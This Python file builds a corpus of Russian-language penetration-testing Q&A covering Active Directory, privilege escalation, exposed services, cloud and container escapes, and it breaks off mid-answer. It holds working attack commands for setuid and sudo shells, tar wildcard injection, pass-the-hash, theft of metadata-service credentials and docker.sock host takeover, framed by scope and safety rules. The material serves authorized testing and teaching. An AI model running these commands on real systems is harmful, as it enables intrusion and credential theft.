#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Corpus part 2: infrastructure, Active Directory, privilege escalation, cloud.

Same contract as part 1: task -> what I run -> how I read the output -> verdict.
Every command is one I actually use; outputs are lab-representative, never
invented findings, and every entry ends with the decision rule that separates
a real hit from noise.
"""

P2 = []


def add(task, answer):
    P2.append({"task": task, "answer": answer})


# ---------------------------------------------------------------- SMB / AD recon
add(
    "Есть диапазон 10.10.20.0/24. Найди Windows-хосты, домен и точки входа без шума.",
    """Начинаю с того, что не шумит и не требует creds: ICMP/ARP-проверка живости, затем 445/139/88/389/5985.

```bash
nmap -sn 10.10.20.0/24 -oG live.gnmap
awk '/Up$/{print $2}' live.gnmap > live.txt
nmap -Pn -p 445,139,88,389,636,5985,3389 -iL live.txt --open -oG smb.gnmap
```

Дальше по 445 — кто вообще отвечает SMB и какой диалект:

```bash
nmap -Pn -p445 --script smb2-security-mode,smb-os-discovery -iL live.txt -oN smb2.txt
```

Ключевые строки, которые решают дальнейший маршрут:

- `SMBv1: True` — старый хост, отдельная ветка (EternalBlue-класс проверяю только если это в scope и хост не критичный).
- `Signing enabled but not required` — кандидат на NTLM relay. Если `required` — relay на этот хост не пойдёт, не трачу время.
- `OS: Windows Server 2016 Standard 14393` — версия определяет, какие патчи вообще имеют смысл проверять.

Домен и DC определяю без авторизации:

```bash
nmap -Pn -p88,389 --script krb5-enum-users --script-args krb5-enum-users.realm=CORP.LOCAL 10.10.20.10
nbtscan -r 10.10.20.0/24
enum4linux-ng -A 10.10.20.10 -oJ dc.json
```

`enum4linux-ng` в `-A` даёт `Domain Name`, `Domain SID`, список пользователей через RID-цикл и password policy (`min length`, `lockout threshold`). Политика блокировки — обязательна до любого спрея: при `lockout threshold: 5` спрей больше 2 паролей на аккаунт — это уже риск локаута, и я останавливаюсь.

Если анонимный `enum4linux-ng` пуст, пробую гостевую сессию и RID-цикл напрямую:

```bash
nxc smb 10.10.20.10 -u '' -p '' --users
nxc smb 10.10.20.10 -u 'guest' -p '' --rid-brute 4000
```

`--rid-brute` даёт имена даже когда `--users` запрещён. Список имён без паролей — это ещё не находка, но это вход в AS-REP/Kerberoast-проверку.

Итог разведки фиксирую таблицей: IP, hostname, домен, DC, signing, SMBv1, список пользователей, политика блокировки. Без этой таблицы дальнейшие шаги превращаются в случайный перебор.""",
)

add(
    "Домен найден. Проверь Kerberoast и AS-REP roast, объясни критерий подтверждения.",
    """Обе атаки требуют только валидного доменного пользователя (или ничего, если есть список имён и включён AS-REP для аккаунта). Начинаю с AS-REP: он не требует пароля вообще.

```bash
# AS-REP roast — пользователи с "Do not require Kerberos preauthentication"
impacket-GetNPUsers CORP.LOCAL/ -usersfile users.txt -dc-ip 10.10.20.10 -no-pass -format hashcat -outputfile asrep.txt
```

Признак успеха — строка вида `$krb5asrep$23$svc_backup@CORP.LOCAL:<hash>`. Один такой хеш = подтверждённая находка «preauth отключён» (CWE-522, слабая конфигурация аутентификации). Если файл пуст, а `users.txt` точно валиден — проверяю, что DC отвечает на 88, и повторяю с `-request`; пустой ответ при живом KDC означает, что флаг снят у всех, и это не находка.

Kerberoast — следующий шаг, нужен любой валидный пользователь:

```bash
impacket-GetUserSPNs CORP.LOCAL/lowpriv:'Password1' -dc-ip 10.10.20.10 -request -outputfile kerb.txt
```

Что важно в выводе: `ServicePrincipalName` и `PasswordLastSet`. Хеши `$krb5tgs$23$*svc_sql$CORP.LOCAL$...` ломаются офлайн; но сама находка — не «хеш получен», а «сервисный аккаунт с SPN имеет пароль, установленный 2019-03-11». Даже без крека это нарушение ротации и избыточных прав.

Практика по креку: `hashcat -m 13100 kerb.txt rockyou.txt` на 4×4090 даёт миллионы H/s, но если пароль не в словаре — не трачу часы. Вместо этого проверяю, что аккаунт уязвим по существу: kerberoastable-аккаунт с `AdminCount=1` — это сразу повышение приоритета, потому что за ним обычно стоит привилегия в домене.

Проверка прав перед кербероастом, чтобы не долбить DC зря:

```bash
nxc ldap 10.10.20.10 -u lowpriv -p 'Password1' -M maq
nxc ldap 10.10.20.10 -u lowpriv -p 'Password1' --query "(objectClass=*)"
```

Вердикт: AS-REP подтверждён наличием `$krb5asrep$` в ответе DC; Kerberoast подтверждён наличием `$krb5tgs$` для аккаунта с SPN. Отсутствие хешей — «не подтверждено», не «безопасно»: мог быть неверный usersfile или отключённый протокол.""",
)

add(
    "Найден SMB без обязательной подписи. Проверь NTLM relay и объясни, что нужно для успеха.",
    """Relay — цепочка из трёх условий, и проверять надо все три, иначе тест бессмысленный:

1. Хост-цель принимает NTLM и не требует signing (`smb2-security-mode` → `Signing enabled but not required`).
2. Есть источник аутентификации, который можно заставить подключиться (responder + триггер: файл-ярлык, LLMNR/NBT-NS, `PetitPotam`, `PrinterBug`).
3. Учётка источника имеет права на цели (локальный админ или делегирование).

Проверяю первое и третье без запуска самой атаки:

```bash
nxc smb 10.10.20.15 -u '' -p '' --gen-relay-list relay.txt
cat relay.txt
```

`--gen-relay-list` пишет только хосты с `signing:False` — это и есть список целей.

Слушаю источник:

```bash
responder -I eth0 -wdv
# в другом окне — триггер
python3 PetitPotam.py -d CORP.LOCAL -u lowpriv -p 'Password1' 10.10.20.50 10.10.20.10
```

Успех в responder — `[SMB] NTLMv2-SSP Client : 10.10.20.50` и `Username : DC01$`. Это машинная учётка DC. Дальше relay:

```bash
impacket-ntlmrelayx -tf relay.txt -smb2support -socks
```

Вердикт «подтверждено» ставится только когда relay реально отдал сессию: `Authenticated against smb://10.10.20.15` и в `socks` появился канал, через который читается `C$`. Одного перехвата NTLMv2 недостаточно — это может быть хеш, который никуда не релеится.

Если signing required на всех хостах, а SMB1 выключен — relay-класс закрыт, пишу «не применимо, проверено на 12 хостах: signing required». Если источник не удалось заставить подключиться (нет LLMNR, нет триггера) — «не подтверждено, требуется позиция в сети».

В отчёт: цель, условие signing, источник, полученная учётка, что именно прочитано через relay. Без последнего пункта это не находка, а описание конфигурации.""",
)

# ---------------------------------------------------------------- Linux privesc
add(
    "Есть shell на Linux под www-data. Нужен root. Действуй по приоритетам и не ломай хост.",
    """Порядок фиксированный: сначала дешёвое и бесшумное, потом всё остальное. Никаких `linpeas` в первый шаг — он генерирует килобайты шума в логах и часто не нужен.

```bash
id; uname -a; cat /etc/os-release | head -3; sudo -n -l 2>&1
```

- `sudo -n -l` без пароля — если показывает `(ALL) NOPASSWD: /usr/bin/...`, это финализация за один шаг.
- `uname -r` — подбираю локальный эксплойт только под точное ядро, без «наугад».

Дальше SUID/SGID и capabilities — самый частый реальный вектор:

```bash
find / -xdev -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
```

SUID-бинарь проверяю по GTFOBins, но не слепо: `pkexec` версии 0.105 — CVE-2021-4034 (PwnKit), `sudo` 1.8.31 — Baron Samedit. Версию смотрю до запуска эксплойта:

```bash
/usr/bin/pkexec --version; sudo --version | head -1
```

Capabilities: `cap_setuid+ep` на `python3` — мгновенный root:

```bash
python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'
```

Если ничего нет — cron и пути:

```bash
ls -la /etc/cron* /var/spool/cron 2>/dev/null
cat /etc/crontab; systemctl list-timers --all | head -20
find / -xdev -writable -type d 2>/dev/null | grep -v -E '^/(proc|sys|tmp|var/tmp|dev)'
```

Критерий: скрипт из cron, который лежит в writable-каталоге или вызывается без абсолютного пути (`PATH`- hijack). Проверяю владельца и права каждого такого скрипта — `-rwxrwxr-x root` в `/opt/scripts` это и есть находка.

Последним — ядро и контейнер:

```bash
cat /proc/1/cgroup; ls -la /.dockerenv 2>/dev/null; capsh --print | head -5
```

В контейнере `--privileged` или смонтированный `docker.sock` — это выход на хост, но только если сокет реально доступен на запись: `ls -l /var/run/docker.sock` и `curl --unix-socket /var/run/docker.sock http://x/version`.

Вердикт по каждому шагу отдельный: `sudo NOPASSWD` — confirmed; SUID-бинарь без известного эксплойта — «поверхность, не эксплуатировано»; writable cron — confirmed только после того, как я записал в скрипт безвредную команду (`id > /tmp/pwn`) и она выполнилась. Писать reverse shell в cron на проде — плохая практика, достаточно маркера.""",
)

add(
    "Как проверить sudo-правила на предмет обхода, если пользователь может запускать только один бинарь?",
    """Один разрешённый бинарь — это уже полный root в большинстве случаев, вопрос только в том, какой именно.

```bash
sudo -n -l
```

Смотрю точный путь и аргументы. `(root) NOPASSWD: /usr/bin/find` — классика:

```bash
sudo find / -exec /bin/sh -p \; -quit
```

`(root) /usr/bin/vi`, `/usr/bin/less`, `/usr/bin/man`, `/usr/bin/awk`, `/usr/bin/env`, `/usr/bin/tar`, `/usr/bin/rsync` — каждый даёт shell или чтение файла через GTFOBins. Проверяю не по памяти, а по факту: запускаю бинарь с аргументом, который должен выполнить `id`, и смотрю, вернулся ли `uid=0`.

Опасный случай — wildcard в аргументах:

```bash
sudo -n -l | grep -E '\*'
# (root) NOPASSWD: /usr/bin/tar -czf /backup/* /var/www
```

Тогда работаю через имя файла:

```bash
cd /var/www && touch -- '--checkpoint=1' '--checkpoint-action=exec=sh privesc.sh'
```

`tar` выполнит `privesc.sh` от root. Это подтверждается только фактическим `id` в выводе.

Если правило указывает на скрипт, который я могу править (`sudo /opt/backup.sh`, а файл writable) — это самый чистый путь: дописываю строку, запускаю через sudo, получаю root. Проверяю `ls -l` и `getfacl`, потому что иногда файл выглядит writable, но ACL это отменяет.

Если ни один вариант не дал root, фиксирую: «правило существует, обход не найден, проверены GTFOBins-техники для N бинарей». Не пишу «безопасно» — только «не эксплуатировано в рамках теста».""",
)

# ---------------------------------------------------------------- Windows privesc
add(
    "Windows-хост, есть пользователь без админских прав. Проверь типовые векторы повышения.",
    """На Windows порядок другой: сначала учётки и токены, потом службы, потом ядро.

```powershell
whoami /priv
whoami /groups
net user %USERNAME%
```

`whoami /priv` — самый информативный вывод. `SeImpersonatePrivilege` включён у служб и IIS-пулов → PrintSpoofer/GodPotato дают SYSTEM на непропатченных сборках:

```powershell
PrintSpoofer.exe -i -c cmd
# или
GodPotato.exe -cmd "cmd /c whoami"
```

Подтверждение — `nt authority\system` в выводе. Если привилегия есть, но эксплойт падает с `STATUS_PRIVILEGE_NOT_HELD`, значит токен фильтруется, и это не находка.

Дальше — некавыченные пути служб и права на бинари:

```powershell
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\\Windows\\" | findstr /i /v """
icacls "C:\\Program Files\\VulnApp\\service.exe"
```

`BUILTIN\\Users:(F)` или `(M)` на exe/dll каталоге, который запускает служба от SYSTEM — подтверждённый вектор. Проверяю перезапуск: `sc qc VulnApp` и `sc stop/start`, но на проде сначала согласую, потому что это простой сервиса.

AlwaysInstallElevated:

```powershell
reg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated
reg query HKCU\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated
```

Оба `0x1` → `msiexec /quiet /qn /i evil.msi` даёт SYSTEM. Один `0x1` — вектор не работает, не трачу время.

Сохранённые креды:

```powershell
cmdkey /list
dir /s /b C:\\Users\\*cred* 2>nul
reg query "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon" 2>nul
```

И только если всё пусто — ядро и патчи:

```powershell
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"
wmic qfe list brief | findstr /i "KB"
```

Сопоставляю отсутствующие KB с известными LPE (MS16-032, CVE-2021-1732, CVE-2022-21882). Проверять эксплойт на живом хосте без согласования не буду: BSOD на проде — это не «подтверждение», а инцидент.

Каждый вектор закрываю явно: confirmed (`whoami` = system), not vulnerable (привилегия отсутствует / патч стоит), not tested (требует перезагрузки сервиса — вне окна).""",
)

# ---------------------------------------------------------------- Network services
add(
    "Проверь периметр на открытые БД и сервисы без аутентификации: 203.0.113.0/24.",
    """Сначала карта портов, потом точечная проверка каждого кандидата. Никаких «нашёл 6379 — значит RCE»: проверяю фактический доступ.

```bash
nmap -Pn -sT --top-ports 2000 --open 203.0.113.0/24 -oG top.gnmap
nmap -Pn -sV -p 6379,27017,9200,5432,3306,11211,2375,8080,9000 -iL hosts.txt -oN svc.txt
```

Redis:

```bash
redis-cli -h 203.0.113.25 ping
redis-cli -h 203.0.113.25 info server | head -5
redis-cli -h 203.0.113.25 config get dir
```

`PONG` + `redis_version` в `info` = без аутентификации. Это подтверждённая находка уровня high: чтение и запись произвольных ключей, а при `config set dir` — запись файлов. Проверять запись файла на проде не буду; достаточно `CONFIG GET dir` и `CONFIG GET dbfilename`, чтобы показать возможность.

MongoDB:

```bash
mongosh --host 203.0.113.30 --eval 'db.adminCommand({listDatabases:1})'
```

Список баз без авторизации — confirmed. `Unauthorized` — закрыто.

Elasticsearch:

```bash
curl -s http://203.0.113.40:9200/_cat/indices?v
curl -s http://203.0.113.40:9200/_cluster/health
```

Индексы в ответе = открытый кластер. Дальше не тяну документы: достаточно `_cat/indices` и одного `_count`, чтобы доказать доступ, и не выгружать ПДн.

Docker API:

```bash
curl -s http://203.0.113.50:2375/version
curl -s http://203.0.113.50:2375/containers/json
```

`ApiVersion` в ответе — это root на хосте через `docker run -v /:/mnt`. Подтверждаю `containers/json`, но контейнер не запускаю: в отчёте указываю «API без TLS-аутентификации, эквивалент root на хосте», а эксплуатацию согласую отдельно.

PostgreSQL/MySQL — проверяю только дефолтные учётки и `trust`:

```bash
PGPASSWORD='' psql -h 203.0.113.60 -U postgres -c 'select version();'
mysql -h 203.0.113.61 -u root --skip-password -e 'select version();'
```

Вердикт: confirmed — есть ответ с данными/версией без пароля. «Порт открыт» — это не находка. «Порт открыт, аутентификация требуется» — наблюдение, не уязвимость (если нет слабого пароля, который я не проверял).""",
)

add(
    "Внутренний DNS отдаёт зону. Что это даёт и как оформить?",
    """AXFR — это не «круто», а конкретная утечка топологии. Проверяю по каждому NS.

```bash
dig NS corp.local +short @10.10.20.10
dig AXFR corp.local @10.10.20.10
```

Успех — полный список записей: `dc01.corp.local A 10.10.20.10`, `vpn`, `git`, `jump`, `printer`, `_ldap._tcp`. Значимость: карта внутренней сети без сканирования, включая имена, которые не светятся в PTR.

Если AXFR закрыт, проверяю зону через `ANY`/`TXT` и перебор имён по словарю — но перебор ограничиваю (100–200 запросов), чтобы не положить DNS и не поднять шум:

```bash
for n in $(head -200 subdomains.txt); do dig +short "$n.corp.local" @10.10.20.10; done | sort -u
```

Оформление: «DNS zone transfer разрешён для 10.10.20.10» → CWE-16/CWE-200, medium. Влияние — раскрытие внутренней топологии; не преувеличивать до high, если в зоне нет ничего чувствительного.

Если зона отдаёт TXT с ключами (SPF, DKIM, верификация) — это отдельное наблюдение, но не отдельная находка.

Проверяю также, что зона не отдаётся снаружи: `dig AXFR corp.local @8.8.8.8` должен вернуть отказ. Если зона отдаётся снаружи — это уже high.""",
)

add(
    "Есть SMTP на 25. Проверь open relay, VRFY и утечки пользователей.",
    """Три разные проверки, не путать.

Open relay:

```bash
swaks --to test@example.org --from ceo@corp.local --server 203.0.113.70 --header-X-Test: relay-check
```

Ответ `250 2.0.0 Ok: queued as ...` на чужой домен = open relay, confirmed (CWE-15). `550 Relaying denied` = закрыто. Проверяю дважды с разными from/to, потому что некоторые серверы разрешают relay только для внутренних.

VRFY/EXPN:

```bash
smtp-user-enum -M VRFY -U users.txt -t 203.0.113.70
```

`252`/`250` для существующего и `550` для несуществующего — утечка валидных адресов. Это low/medium: помогает фишингу и спрею, но само по себе не доступ.

STARTTLS и сертификат:

```bash
openssl s_client -connect 203.0.113.70:25 -starttls smtp -brief </dev/null
```

Смотрю CN/SAN, срок, поддержку TLS 1.0/1.1. Старый TLS — отдельная находка, но только если сервер реально согласовывает:

```bash
nmap -Pn -p25 --script ssl-enum-ciphers 203.0.113.70
```

Важно: не отправляю реальную почту на внешние адреса без разрешения. Для теста relay достаточно адреса в домене самого заказчика или `test@example.org` с явным согласованием. Если согласования нет — проверяю только ответ на `RCPT TO` для внешнего домена и не завершаю `DATA`:

```bash
swaks --to test@example.org --from ceo@corp.local --server 203.0.113.70 --quit-after RCPT
```

`250` после RCPT для внешнего домена — уже признак relay-поведения; `DATA` не отправляю.""",
)

# ---------------------------------------------------------------- TLS / crypto
add(
    "Проверь TLS на внешнем сервисе: версии, шифры, сертификат, HSTS.",
    """Один прогон `nmap` + один `openssl` + один `curl` закрывают 90% вопросов.

```bash
nmap -Pn -p443 --script ssl-enum-ciphers,ssl-cert 203.0.113.80
openssl s_client -connect 203.0.113.80:443 -servername app.example.com </dev/null 2>/dev/null | openssl x509 -noout -subject -issuer -dates -ext subjectAltName
curl -sI https://app.example.com | grep -i -E 'strict-transport|server|alt-svc'
```

Что считаю находкой:

- TLS 1.0/1.1 согласуется → medium (CWE-326), подтверждаю `openssl s_client -tls1`.
- `RC4`, `3DES`, `EXPORT` в списке → medium, но только если реально выбираются: `openssl s_client -cipher RC4-SHA`.
- Сертификат просрочен или CN не совпадает с хостом → low/medium, подтверждаю `curl` без `-k`: ошибка `certificate has expired`.
- HSTS отсутствует на логине → low, отдельно от TLS.

Не пишу «слабый TLS», если `ssl-enum-ciphers` показывает только `TLSv1.2/1.3` и AEAD-шифры. Оценка `A` — это не находка, и я не раздуваю отчёт.

Отдельно проверяю, не отдаёт ли сервер внутренние имена в SAN — это наблюдение для разведки, не уязвимость.""",
)

# ---------------------------------------------------------------- Cloud
add(
    "Проверь S3-бакеты компании на публичный доступ: company-assets, company-backups, company-logs.",
    """Проверяю тремя запросами на каждый бакет, потому что «403» и «404» означают разное.

```bash
for b in company-assets company-backups company-logs; do
  echo "== $b"
  curl -s -o /dev/null -w 'list  %{http_code}\\n' "https://$b.s3.amazonaws.com/"
  curl -s -o /dev/null -w 'head  %{http_code}\\n' -I "https://$b.s3.amazonaws.com/"
  curl -s "https://$b.s3.amazonaws.com/?acl" | head -c 400; echo
done
```

Расшифровка:

- `200` на list — публичный `ListBucket`, confirmed high. В отчёте показываю первые 3–5 имён объектов, не выгружаю содержимое.
- `403 AccessDenied` — бакет существует, листинг закрыт. Проверяю известные имена объектов и `?acl`.
- `404 NoSuchBucket` — имени нет.

Проверка записи — только если есть разрешение и отдельный тестовый префикс:

```bash
curl -s -X PUT --data 'poc' "https://company-assets.s3.amazonaws.com/pentest-poc.txt" -w '%{http_code}\\n'
curl -s -X DELETE "https://company-assets.s3.amazonaws.com/pentest-poc.txt" -w '%{http_code}\\n'
```

`200` на PUT — public write, critical. Удаляю за собой сразу.

Дополнительно — policy status и шифрование:

```bash
curl -s "https://company-assets.s3.amazonaws.com/?policyStatus"
aws s3api get-bucket-acl --bucket company-assets 2>&1 | head -20
```

Если AWS CLI не настроен, `?acl` через curl достаточно для чтения грантов.

Вердикт: public list/write подтверждаю фактическим ответом с данными. «Бакет существует» — не находка. Не перечисляю чужие бакеты за пределами согласованного списка имён.""",
)

add(
    "Есть метаданные облачной VM. Проверь, можно ли достать IAM-креды через SSRF.",
    """Проверка идёт от SSRF-точки, а не «напрямую». Сначала убеждаюсь, что метаданные вообще доступны из контекста приложения.

```bash
# из шелла на хосте — проверка, что IMDS живой
curl -s -m 3 -H 'Metadata-Flavor: Google' http://169.254.169.254/computeMetadata/v1/
curl -s -m 3 http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

Для AWS IMDSv1 не требует заголовка. Если `iam/security-credentials/` возвращает имя роли, дальше:

```bash
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/app-role
```

Ответ с `AccessKeyId`, `SecretAccessKey`, `Token` = подтверждённая компрометация роли. Проверяю права минимальным вызовом:

```bash
AWS_ACCESS_KEY_ID=... AWS_SECRET_ACCESS_KEY=... AWS_SESSION_TOKEN=... aws sts get-caller-identity
```

Если IMDSv2 обязателен (`401` без токена), SSRF-эксплуатация требует PUT-запроса за токеном — это уже отдельное условие, и я честно пишу: «IMDSv2 включён, эксплуатация через SSRF требует поддержки PUT и заголовков; проверено, что прямой GET блокируется».

Через SSRF:

```bash
curl -s 'https://app.example.com/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/'
```

Ответ с именем роли в теле = SSRF + доступ к IMDS. Дальше не вытаскиваю ключи через приложение, если это не согласовано: достаточно `iam/security-credentials/<role>` без последнего сегмента, чтобы доказать чтение.

В отчёт: точка SSRF, ответ IMDS, роль, оценка прав роли (по `get-caller-identity` и одному `list-*` вызову). Не приписываю роли admin, если не проверил.""",
)

# ---------------------------------------------------------------- Containers
add(
    "Приложение в Kubernetes. Проверь, есть ли выход за пределы пода.",
    """Начинаю с того, что видно изнутри пода, без экзотики.

```bash
cat /var/run/secrets/kubernetes.io/serviceaccount/token | cut -c1-20; echo
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace
curl -s --cacert /var/run/secrets/kubernetes.io/serviceaccount/ca.crt \\
  -H "Authorization: Bearer $(cat /var/run/secrets/kubernetes.io/serviceaccount/token)" \\
  https://kubernetes.default.svc/api/v1/namespaces/$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace)/pods
```

Если API отвечает списком подов — у сервис-аккаунта есть `list pods`. Дальше проверяю права:

```bash
kubectl auth can-i --list 2>/dev/null || echo "kubectl absent"
```

Без kubectl — через API:

```bash
TOK=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
for r in pods secrets configmaps; do
  code=$(curl -s -o /dev/null -w '%{http_code}' --cacert /var/run/secrets/kubernetes.io/serviceaccount/ca.crt \\
    -H "Authorization: Bearer $TOK" https://kubernetes.default.svc/api/v1/namespaces/default/$r)
  echo "$r $code"
done
```

`200` на `secrets` = чтение секретов кластера, critical. Показываю один `metadata.name`, не тело секрета.

Монтирование хоста:

```bash
mount | grep -E 'hostpath|/var/lib|docker.sock'
ls -l /var/run/docker.sock 2>/dev/null
capsh --print | grep -E 'cap_sys_admin|cap_sys_ptrace'
```

`hostPath /` + `CAP_SYS_ADMIN` = выход на ноду. Подтверждаю записью маркера в `/host/tmp/poc` и чтением его с хоста (если есть доступ к хосту для проверки). Без подтверждения — «потенциальный выход, не эксплуатировано».

Вердикт по каждому пункту отдельно. Не смешиваю «есть токен» и «есть права»: токен без RBAC — это не находка.""",
)

add(
    "Найден docker.sock в контейнере. Как доказать влияние, не ломая хост?",
    """`docker.sock` на запись = root на хосте, но доказывать это надо без запуска привилегированного контейнера, который что-то сломает.

```bash
ls -l /var/run/docker.sock
curl -s --unix-socket /var/run/docker.sock http://localhost/version | head -c 300
curl -s --unix-socket /var/run/docker.sock http://localhost/containers/json?limit=3 | head -c 500
```

`/version` с `ApiVersion` и `/containers/json` со списком — уже подтверждение полного контроля над демоном.

Минимальное доказательство выхода на хост — запуск `alpine` с монтированием корня хоста и чтением `/etc/hostname`:

```bash
curl -s --unix-socket /var/run/docker.sock -X POST http://localhost/containers/create \\
  -H 'Content-Type: application/json' \\
  -d '{"Image":"alpine","Cmd":["cat","/host/etc/hostname"],"HostConfig":{"Binds":["/:/host"],"AutoRemove":true}}'
```

Затем `start` и `logs`. Имя хоста в логах = подтверждённый выход. Контейнер удаляется автоматически (`AutoRemove`), образ `alpine` обычно уже есть; если нет — `pull` не делаю без сети/согласования.

Альтернатива без создания контейнера — `docker exec` в существующий контейнер с привилегиями:

```bash
curl -s --unix-socket /var/run/docker.sock "http://localhost/containers/json" | jq -r '.[0].Id'
```

Вердикт: confirmed, если прочитан файл хоста. Если сокет доступен только на чтение — это не root, пишу «сокет доступен, запись запрещена».""",
)

# ---------------------------------------------------------------- Credentials
add(
    "Собран список валидных пользователей. Как безопасно проверить пароли, не заблокировав учётки?",
    """Спрей — самая частая причина инцидента на тесте. Сначала политика, потом расчёт, потом один проход.

```bash
nxc smb 10.10.20.10 -u '' -p '' --pass-pol
```

Смотрю `Lockout threshold`, `Lockout duration`, `Reset account lockout counter`. Правило: максимум `threshold - 2` попыток на аккаунт за окно, и никогда не больше одного прохода.

Порядок: сначала один пароль на всех пользователей (low-and-slow), потом второй, с паузой больше окна сброса.

```bash
nxc smb 10.10.20.0/24 -u users.txt -p 'Autumn2026!' --continue-on-success --no-bruteforce -t 4
```

`--no-bruteforce` критичен: он фиксирует пару user:pass и перебирает хосты, а не пароли. `-t 4` ограничивает параллельность, чтобы не выглядеть как атака.

Успех — `[+] CORP.LOCAL\\svc_backup:Autumn2026! (Pwn3d!)`. Без `Pwn3d!` — валидная учётка без админских прав, тоже результат, но другой приоритет.

Керберос-спрей безопаснее по локаутам, если политика различает:

```bash
nxc ldap 10.10.20.10 -u users.txt -p 'Autumn2026!' --kerberos
```

Если `Lockout threshold: 0` (без блокировки) — всё равно не долблю: шум в логах и риск для сервисных учёток.

Пароли беру из контекста: название компании + сезон + год, `Company2026!`, `Welcome1`. Не лью rockyou на AD.

Вердикт: confirmed — есть `[+]` с валидной парой. Не подтверждено — ноль попаданий, и это не «слабых паролей нет», а «проверен один пароль на N учёток».""",
)

add(
    "Найден хеш NTLM. Объясни, как отличить pass-the-hash от крека и что писать в отчёт.",
    """Два разных пути, и в отчёте они выглядят по-разному.

Pass-the-hash не требует пароля:

```bash
nxc smb 10.10.20.0/24 -u administrator -H 'aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0' --local-auth
impacket-psexec CORP.LOCAL/administrator@10.10.20.15 -hashes :31d6cfe0d16ae931b73c59d7e0c089c0
```

`[+] (Pwn3d!)` = хеш рабочий и даёт админский доступ. Это подтверждённая находка «повторное использование NTLM-хеша», даже если пароль неизвестен. В отчёт: где получен хеш (дамп LSASS / SAM / из конфига), на какие хосты он проходит, сколько хостов проверено.

Крек:

```bash
hashcat -m 1000 ntlm.txt rockyou.txt -r rules/best64.rule -w 4
```

На 4×4090 NTLM идёт сотни GH/s, но если пароль сложный — часы без результата. Ограничиваю время (например, 20 минут на хеш) и фиксирую «крек не выполнен за отведённое время».

Ключевое различие для отчёта:

- PTH сработал → влияние подтверждено фактом доступа, CVSS по компоненту аутентификации.
- Крек дал пароль → дополнительно подтверждает слабую парольную политику; это отдельная находка, не дубль PTH.

Не пишу «хеш скомпрометирован» как уязвимость сам по себе: находка — это доступ, который хеш даёт, или слабость, которая позволила его получить (например, `wdigest` включён, или хеш лежал в открытом файле).""",
)

# ---------------------------------------------------------------- Web infra
add(
    "Проверь Jenkins/Tomcat на типовые проблемы доступа.",
    """Jenkins:

```bash
curl -s -o /dev/null -w '%{http_code}\\n' https://ci.example.com/script
curl -s -o /dev/null -w '%{http_code}\\n' https://ci.example.com/manage
curl -s https://ci.example.com/api/json?tree=jobs[name] | head -c 400
```

`/script` с `200` и Groovy-консолью = RCE без аутентификации, critical. Подтверждаю без выполнения команд: наличие формы `Groovy script` в теле. Выполнение `println 1+1` — только с согласованием.

`/api/json` без авторизации отдаёт список job'ов — утечка имён и веток, low/medium.

Tomcat:

```bash
curl -s -o /dev/null -w '%{http_code}\\n' https://app.example.com/manager/html
curl -s -o /dev/null -w '%{http_code}\\n' https://app.example.com/host-manager/html
```

`401` — норма. `200` — менеджер открыт, и деплой WAR даёт RCE. Проверяю дефолтные креды только если есть `401` и это в scope: `tomcat:tomcat`, `admin:admin`, `tomcat:s3cret`.

Если менеджер открыт, доказательство — страница со списком приложений, а не загрузка WAR. Влияние описываю как «деплой произвольного приложения», без фактического деплоя на проде.

Actuator (Spring Boot):

```bash
for p in env health heapdump mappings; do
  curl -s -o /dev/null -w "$p %{http_code}\\n" https://app.example.com/actuator/$p
done
```

`/actuator/env` с `200` — утечка конфигурации и часто паролей; `heapdump` — дамп памяти с токенами. Это high, подтверждается наличием JSON с `propertySources`.""",
)

add(
    "Нужно проверить Cloudflare-защищённый сайт. Как обойти защиту, не ломая правила?",
    """Cloudflare решает две разные задачи: блокирует по TLS/JA3 и по JS-челленджу. Обход начинается с диагностики, а не с атаки.

```bash
curl -sI https://target.example/ | grep -i -E 'server|cf-ray|cf-cache|cf-mitigated'
curl -s -o /dev/null -w 'code=%{http_code} tls=%{time_appconnect}\\n' https://target.example/
```

- `server: cloudflare` + `cf-ray` — трафик идёт через CF.
- `cf-mitigated: challenge` — JS-челлендж, обычный curl не пройдёт.

Дальше — клиент с правильным TLS-отпечатком:

```bash
curl-impersonate -s -o page.html -w '%{http_code} %{size_download}\\n' https://target.example/
cf-fetch https://target.example/ -o page.html
```

`curl-impersonate` подставляет JA3 Chrome; `cf-fetch` (curl_cffi) делает то же через Python. Если размер страницы совпадает с браузерным (я сравниваю с эталоном из headless Chromium), защита пройдена на транспортном уровне.

JS-челлендж:

```bash
cloudscraper https://target.example/
# или headless-браузер
agent-browser open https://target.example/ && agent-browser get title
```

Правило: не обхожу challenge перебором и не пытаюсь «сломать» CF. Если сайт отдаёт 403 на все клиенты — фиксирую «защита активна, тестирование ограничено», а не долблю.

При тестировании через CF обязательно учитываю кэш: `cf-cache-status: HIT` означает, что мой payload мог не дойти до приложения. Для проверок injection добавляю `Cache-Control: no-cache` и уникальный параметр, иначе получаю ложные выводы.

Отдельно: CF скрывает origin. Если найден origin-IP (по DNS-истории, сертификатам, почтовым заголовкам), тестирую его напрямую только в рамках scope и с осторожностью: обход CF — это не «находка», а метод тестирования, и в отчёт он идёт как условие.""",
)

# ---------------------------------------------------------------- Reporting
add(
    "Как отличить ложное срабатывание сканера от реальной находки? Дай процедуру.",
    """Процедура из четырёх шагов, применяю к каждой находке сканера до отчёта.

1. Воспроизведение вручную. Беру из сканера точный запрос и повторяю curl'ом. Если `curl` не воспроизводит — сканер ошибся (кэш, разная сессия, WAF-ответ).

2. Контрольная пара. Для каждой находки нужен baseline и exploit с одинаковыми условиями. Разница должна быть измеримой: код, размер, время, содержимое. Если разницы нет — находка не подтверждена, независимо от того, что написал сканер.

